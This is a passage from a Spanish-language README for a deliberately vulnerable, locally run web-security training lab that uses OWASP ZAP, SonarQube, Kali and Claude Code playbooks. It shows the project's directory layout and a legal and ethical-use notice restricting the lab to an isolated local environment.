├── reports/                     # Generados en cada sesión (no se versionan)
│   ├── zap/                     # Reportes de OWASP ZAP
│   ├── sonar/                   # Exports de SonarQube
│   ├── findings/                # Hallazgos documentados por Claude Code
│   └── manual/                  # Capturas y notas manuales
│
├── .claude/
│   ├── CLAUDE.md                # Contexto y reglas para Claude Code
│   ├── settings.json            # MCP servers y permisos del proyecto
│   └── skills/                  # Playbooks metodológicos
│       ├── recon-web/
│       ├── zap-perimeter-review/
│       ├── sonar-sast-review/
│       ├── kali-lab-pentest/
│       ├── map-findings-to-code/
│       └── harden-from-findings/
│
├── docker-compose.yml
├── Makefile
├── LICENSE
└── README.md
```

---

> Construir software rápido sin entender cómo se rompe es una apuesta. Este laboratorio convierte esa apuesta en aprendizaje concreto.
>
> Si rompes el lab, `make reset` lo deja como nuevo.

---

## Aviso legal y uso ético

### Propósito exclusivamente educativo

Este repositorio fue creado con fines pedagógicos para la comunidad técnica hispanoablante. Cada vulnerabilidad, credencial débil y configuración insegura fue sembrada **a propósito** con el único objetivo de enseñar cómo identificarlas, comprenderlas y remediarlas en un entorno controlado.

**El conocimiento que adquieras aquí debe usarse para construir software más seguro, nunca para dañar.**

### Uso autorizado

Al clonar y ejecutar este laboratorio aceptas que:

- Lo usarás **exclusivamente en tu máquina local**, en la red Docker aislada que provee el repositorio.
- No expondrás ningún servicio del lab a internet ni a redes que no controles completamente.
- No aplicarás las técnicas demostradas aquí contra sistemas reales sin **autorización explícita y documentada** de sus propietarios.
- Eres el único responsable del uso que hagas de las herramientas y conocimientos obtenidos.

### Actividades no autorizadas

El acceso no autorizado a sistemas informáticos es un **delito tipificado en la legislación de Colombia y de la mayoría de países** (Ley 1273 de 2009 en Colombia; CFAA en EE.UU.; Directiva NIS2 en Europa). Las técnicas de este lab incluyen fuerza bruta, SQL injection y escalada de privilegios. Aplicarlas fuera de este entorno sin autorización puede tener consecuencias legales graves.

Si quieres practicar en entornos adicionales, hazlo en plataformas diseñadas para eso: [HackTheBox](https://www.hackthebox.com), [TryHackMe](https://tryhackme.com), [PentesterLab](https://pentesterlab.com) o bug bounty programs con scope definido.

### Errores y limitaciones

Este proyecto fue desarrollado para una sesión educativa y **puede contener errores**, configuraciones subóptimas o simplificaciones pedagógicas. No representa las mejores prácticas de infraestructura de producción — por diseño, representa exactamente lo contrario.

Si encuentras un error, una imprecisión técnica o una mejora pedagógica, abre un issue o un pull request. Las contribuciones de la comunidad son bienvenidas.

### Sin garantías

El software se entrega **"tal cual"**, sin garantías de ningún tipo. El autor no es responsable de daños directos o indirectos derivados del uso de este repositorio, incluyendo pérdida de datos, interrupciones de servicio o consecuencias legales por mal uso.

### Herramientas de terceros

Este lab integra herramientas open source de terceros (OWASP ZAP, Kali Linux, SonarQube, Trivy, Hydra, sqlmap, entre otras). Cada una tiene su propia licencia y condiciones de uso. Consulta su documentación oficial antes de usarlas en contextos distintos a este laboratorio.

---

*Creado con ❤️ para la comunidad técnica por Andrés Caicedo — Tribu iA Colombia, 2026. Licencia MIT.*
